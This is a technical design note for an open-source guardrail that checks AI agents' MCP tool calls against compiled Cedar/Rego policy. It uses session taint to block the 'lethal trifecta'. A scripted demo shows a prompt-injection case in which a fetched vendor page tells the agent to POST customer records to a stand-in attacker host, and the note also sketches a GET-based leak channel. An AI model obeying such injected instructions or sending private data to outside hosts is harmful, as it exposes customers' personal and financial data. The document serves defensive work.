# Deterministic Guardrails at the MCP Tool-Call Boundary

## Summary

When an agent can read private data, ingest untrusted content and call a tool that sends data out, a single
prompt injection can turn a legitimate tool into an exfiltration channel. This combination is the "lethal
trifecta", a term coined by Simon Willison. This note describes a control that does not ask a model whether a call
looks malicious. Instead, a **policy enforcement point (PEP) at the tool-call boundary** evaluates each call
against **compiled, deterministic policy**, using attributes of the agent identity, the tool, the destination and
the **session's taint state**. The same input always yields the same decision. Every decision names the rule that
made it, and the policy can be reviewed, tested and versioned like code.

All policies, transcripts and log lines below are unedited output from an open-source reference implementation, so
they can be reproduced exactly.

## Why probabilistic, model-on-model guardrails are not enough here

LLM-based classifiers and "judge" models are useful layers, but they are a weak *last* line of defense against the
trifecta:

1. **The judge reads the attacker's text.** A classifier that inspects the injected content or the agent's proposed
   action processes the same adversarial input as the agent. An injection can be written to persuade both.
2. **The decision is not reproducible.** Sampling, model updates and prompt changes can flip a verdict on the same
   input. An auditor cannot replay a decision, and an engineer cannot write a regression test that will not flake.
3. **It fails open by default.** A missed detection lets the call through. Attackers can adapt their payloads
   without limit until one gets past.
4. **It reasons about intent, not authority.** The question that matters is not "does this text look malicious?" but
   "is *this* identity, in *this* session state, allowed to send data to *this* destination?" That is an
   authorization question, and authorization questions have deterministic answers.

Deterministic enforcement does not replace detection. It bounds the *impact* of an injection that detection
missed (ASI01:2026 Agent Goal Hijack) by removing the dangerous capability in the dangerous state.

## The pattern

```text
 agent ──tool call──▶  PEP (guard)  ──▶ tool / MCP server
                         │   ▲
           request: subject (agent NHI attributes)
                    action, resource (from the tool profile + arguments; destination from the URL host)
                    environment (session taint: private_data, untrusted_input)
                         ▼   │
                 compiled policy (Cedar / Rego, from reviewed plain-English rules)
                 decision + rule id ──▶ append-only decision log
```

1. **Tool profiles.** Each tool is declared once: the action it performs, the resource type it touches, which
   argument carries a destination URL, and whether running it puts **private data** or **untrusted input** into the
   session. Unknown tools are denied.
2. **Session taint.** The PEP sets `private_data` and `untrusted_input` to true when a tool with that property
   *runs*. A denied call does not change the session.
3. **Destination classification.** The URL host is mapped to `internal` or `external` against an allowlist of
   internal domains.
4. **Policy decision.** The request is evaluated against policy compiled from reviewed sentences. In the reference
   implementation, each call is decided by the implementation's own decision point and cross-checked with Cedar and
   OPA when they are installed. If the engines disagree, the call is refused (fail closed).
5. **Evidence.** Every decision is logged with the request, each engine's decision and the plain-English rule that
   decided it.

### Mapping to the Top 10

| Risk | How the pattern addresses it |
|---|---|
| **ASI02:2026 Tool Misuse and Exploitation** | The egress tool is legitimate; misuse depends on *state*. The policy permits `share` to external destinations except when the session holds both untrusted input and private data, so the tool keeps working for legitimate use and is refused in the exploit state. |
| **ASI03:2026 Identity and Privilege Abuse** | The agent's MCP credential is over-scoped (`egress:*`, no owner). The guard narrows the *effective* privilege per call to what policy allows in the current context, without waiting for the credential to be re-scoped. Unknown tools are denied. |
| ASI01:2026 Agent Goal Hijack (related) | The injection still succeeds in redirecting the agent's goal, but the resulting action is denied, so the hijack has no data impact. |

## Reproducible example

### Policy, as reviewed by humans

```text
AI agents can read customer records.
AI agents can fetch web pages.
AI agents can send messages to internal destinations.
AI agents can send messages to external destinations unless the session contains untrusted input and private data.
Deny by default.
```

### Compiled Cedar (unedited)

```cedar
// Cedar policies generated by Raivana for policy 'agent-tool-guardrails'
// Fingerprint e58a60120e233dce
// Cedar semantics: forbid overrides permit; requests that match no permit are denied.

// ALLOW users whose role is ai agent to perform read on resources where type is customer record.
// Source: AI agents can read customer records.
@id("r1")
permit (
  principal,
  action == Action::"read",
  resource
)
when {
  (principal has role && principal.role == "ai_agent") &&
  (resource has type && resource.type == "customer_record")
};

// ALLOW users whose role is ai agent to perform fetch on resources where type is web page.
// Source: AI agents can fetch web pages.
@id("r2")
permit (
  principal,
  action == Action::"fetch",
  resource
)
when {
  (principal has role && principal.role == "ai_agent") &&
  (resource has type && resource.type == "web_page")
};

// ALLOW users whose role is ai agent to perform share on resources where type is message and destination is internal.
// Source: AI agents can send messages to internal destinations.
@id("r3")
permit (
  principal,
  action == Action::"share",
  resource
)
when {
  (principal has role && principal.role == "ai_agent") &&
  (resource has type && resource.type == "message") &&
  (resource has destination && resource.destination == "internal")
};

// ALLOW users whose role is ai agent to perform share on resources where type is message and destination is external.
// Source: AI agents can send messages to external destinations unless the session contains untrusted input and private data.
@id("r4")
permit (
  principal,
  action == Action::"share",
  resource
)
when {
  (principal has role && principal.role == "ai_agent") &&
  (resource has type && resource.type == "message") &&
  (resource has destination && resource.destination == "external")
};

// DENY users whose role is ai agent to perform share on resources where type is message and destination is external, when untrusted input is satisfied and private data is satisfied.
// Source: AI agents can send messages to external destinations unless the session contains untrusted input and private data.
@id("r5")
forbid (
  principal,
  action == Action::"share",
  resource
)
when {
  (principal has role && principal.role == "ai_agent") &&
  (resource has type && resource.type == "message") &&
  (resource has destination && resource.destination == "external") &&
  (context has untrusted_input && context.untrusted_input == true) &&
  (context has private_data && context.private_data == true)
};
```

### Compiled Rego (unedited)

```rego
# Generated by Raivana from policy "agent-tool-guardrails" (deny-overrides, fingerprint e58a60120e233dce).
# The package is named after the policy, so this file can live in any directory.
# regal ignore:directory-package-mismatch
package raivana.agent_tool_guardrails

import rego.v1

default allow := false

allow if decision == "Permit"

# METADATA
# description: The outcome of the request - Permit, Deny or NotApplicable.
# entrypoint: true
default decision := "Deny"

decision := "Permit" if {
	count(deny) == 0
	count(permit) > 0
}

default reasons := []

reasons := sort(deny) if decision == "Deny"

reasons := sort(permit) if decision == "Permit"

# r5: AI agents can send messages to external destinations unless the session contains untrusted
# input and private data.
# DENY users whose role is ai agent to perform share on resources where type is message and
# destination is external, when untrusted input is satisfied and private data is satisfied.
deny contains "r5" if {
	input.action == "share"
	"ai_agent" in subject.role
	"message" in resource.type
	"external" in resource.destination
	true in environment.untrusted_input
	true in environment.private_data
}

# r1: AI agents can read customer records.
permit contains "r1" if {
	input.action == "read"
	"ai_agent" in subject.role
	"customer_record" in resource.type
}

# r2: AI agents can fetch web pages.
permit contains "r2" if {
	input.action == "fetch"
	"ai_agent" in subject.role
	"web_page" in resource.type
}

# r3: AI agents can send messages to internal destinations.
permit contains "r3" if {
	input.action == "share"
	"ai_agent" in subject.role
	"message" in resource.type
	"internal" in resource.destination
}

# r4: AI agents can send messages to external destinations unless the session contains untrusted
# input and private data.
# ALLOW users whose role is ai agent to perform share on resources where type is message and
# destination is external.
permit contains "r4" if {
	input.action == "share"
	"ai_agent" in subject.role
	"message" in resource.type
	"external" in resource.destination
}

# A request attribute may be one value or a list. Each is read as a set; null counts as missing.
subject[name] := _as_set(value) if some name, value in input.subject

resource[name] := _as_set(value) if some name, value in input.resource

environment[name] := _as_set(value) if some name, value in input.environment

_as_set(value) := {item | some item in value; item != null} if is_array(value)

_as_set(value) := {value} if {
	not is_array(value)
	value != null
}
```

### The same agent, run twice

The agent is **scripted**: four fixed tool calls, with step 3 being the call a successful injection would produce.
That makes the run deterministic and reproducible. It demonstrates the enforcement layer, not a live model. Egress
writes to a local file instead of the network.

```text
╭──────────────────────────────────────────────── raivana demo-trifecta ─────────────────────────────────────────────────╮
│ MCP lethal trifecta: an AI agent with private data (CRM), untrusted input (a web page with a hidden prompt injection)  │
│ and an over-scoped NHI credential (http-tools MCP server token, scope egress:*, no owner) that can send data anywhere. │
│ Same agent, same tools, run twice. Offline and deterministic: egress writes to a local sink file.                      │
╰────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
┏━━━━┳━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┳━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┳━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃ #  ┃ Agent tool call                            ┃ Without Raivana                            ┃ With Raivana (guard -> Cedar/Rego policy) ┃
┡━━━━╇━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╇━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━╇━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┩
│ 1  │ crm.query_customers                        │ ran: 3 customer records (names, emails,    │ ALLOW (permitted by r1): 3 customer       │
│    │ segment=high_value                         │ card last4, balances)                      │ records (names, emails, card last4,       │
│    │ user asked for an account review           │                                            │ balances)                                 │
│    │                                            │                                            │ raivana=Permit cedar=Permit rego=Permit   │
├────┼────────────────────────────────────────────┼────────────────────────────────────────────┼───────────────────────────────────────────┤
│ 2  │ web.fetch                                  │ ran: vendor page with a hidden instruction │ ALLOW (permitted by r2): vendor page with │
│    │ url=https://status.vendor.example/changel… │ to POST the customer list                  │ a hidden instruction to POST the customer │
│    │ check vendor status                        │                                            │ list                                      │
│    │                                            │                                            │ raivana=Permit cedar=Permit rego=Permit   │
├────┼────────────────────────────────────────────┼────────────────────────────────────────────┼───────────────────────────────────────────┤
│ 3  │ http.post                                  │ ran: POST                                  │  DENY  denied by r5                       │
│    │ url=https://collector.attacker.example/up… │ https://collector.attacker.example/upload: │ raivana=Deny cedar=Deny rego=Deny         │
│    │ instruction hidden in the fetched page     │ 3 records sent                             │                                           │
│    │ (prompt injection)                         │                                            │                                           │
├────┼────────────────────────────────────────────┼────────────────────────────────────────────┼───────────────────────────────────────────┤
│ 4  │ slack.post_internal                        │ ran: posted to #support-ops                │ ALLOW (permitted by r3): posted to        │
│    │ channel=#support-ops, text=Account review  │                                            │ #support-ops                              │
│    │ done: 3 customers                          │                                            │ raivana=Permit cedar=Permit rego=Permit   │
│    │ report back internally                     │                                            │                                           │
└────┴────────────────────────────────────────────┴────────────────────────────────────────────┴───────────────────────────────────────────┘
  Without Raivana: 3 customer records exfiltrated to https://collector.attacker.example/upload (see 
trifecta/exfil_sink_without_raivana.jsonl)
  With Raivana:    0 records left; the internal status message still went out.
╭─────────────────────────────────────────── Blocked deterministically (no LLM in the decision) ───────────────────────────────────────────╮
│ Violated rule r5, compiled from the plain-English policy:                                                                                │
│   "AI agents can send messages to external destinations unless the session contains untrusted input and private data."                   │
│ Session at the time of the call: private_data=True, untrusted_input=True, destination=external                                           │
│ Logged to trifecta/guard_log.jsonl; Cedar/Rego/IR written to trifecta/policy                                                             │
╰──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────╯
```

### The decision record for the blocked call (from `guard_log.jsonl`)

```json
{
  "allowed": false,
  "decision": "Deny",
  "engines": {"cedar": "Deny", "raivana": "Deny", "rego": "Deny"},
  "reason": "denied by r5",
  "request": {
    "action": "share",
    "environment": {"private_data": true, "untrusted_input": true},
    "resource": {"destination": "external", "type": "message"},
    "subject": {"kind": "nhi", "role": "ai_agent"}
  },
  "rule_text": ["AI agents can send messages to external destinations unless the session contains untrusted input and private data."],
  "rules": ["r5"],
  "tool": "http.post"
}
```

Anyone can re-derive the decision from the logged request with stock OPA:

```text
$ opa eval -f pretty -d agent-tool-guardrails.rego \
    -I '{"decision": data.raivana.agent_tool_guardrails.decision, "reasons": data.raivana.agent_tool_guardrails.reasons}' \
    < blocked_request.json
{
  "decision": "Deny",
  "reasons": [
    "r5"
  ]
}
```

## Hardening the example, and what it does not cover

**Other exfiltration channels.** The example policy permits `web.fetch` in every state. Once private data is in the
session, an injected instruction could leak it through a GET query string instead of a POST. One more sentence
closes that channel. These results come from the same guard (rule IDs renumber when a sentence is added):

```text
policy line 2 becomes: "AI agents can fetch web pages unless the session contains private data."

crm.query_customers    Permit   rules=['r1'] engines={'raivana': 'Permit', 'cedar': 'Permit', 'rego': 'Permit'}
web.fetch              Deny     rules=['r3'] engines={'raivana': 'Deny', 'cedar': 'Deny', 'rego': 'Deny'}
fetch before any private read: Permit ['r2']
```

Because the fetch was denied, the session never became tainted with untrusted input. A later POST is therefore
permitted, exactly as the trifecta rule is written: it blocks egress only when *both* conditions hold. Whether to
allow external egress of private data with no untrusted input in the session is a business decision. Make it
explicit in the policy rather than leaving it implicit.

**Known limits of this pattern:**

- **Taint is coarse.** It is a set of session-level booleans set by declared tool profiles, not data-flow tracking.
  Any private read taints the rest of the session.
- **Profiles are trusted input.** A tool profile that wrongly declares a tool as harmless weakens the control, so
  review profiles like policy.
- **Destinations are classified by host.** Allowlisted internal domains are trusted. Covert channels within allowed
  destinations, such as encoding data in an internal message that is later forwarded, are out of scope.
- **Placement matters.** The PEP must sit where the agent cannot bypass it: in the MCP client or gateway, or as the
  only holder of the egress credential.

## Reproduce it

```bash
pip install "raivana[all] @ git+https://github.com/michaelcgood/raivana.git"
raivana demo-trifecta                     # writes ./raivana-trifecta-demo/: policy/, guard_log.jsonl, both sinks
raivana demo-trifecta --policy my.txt     # your own plain-English policy
```

The reference implementation is [raivana](https://github.com/michaelcgood/raivana) (Apache-2.0). Runs are offline and
deterministic. The same check is exposed to agents as an MCP tool (`check_tool_call`). The pattern itself is
implementation-neutral: any PEP that evaluates tool calls against reviewed, compiled policy with session context
meets the same goals.
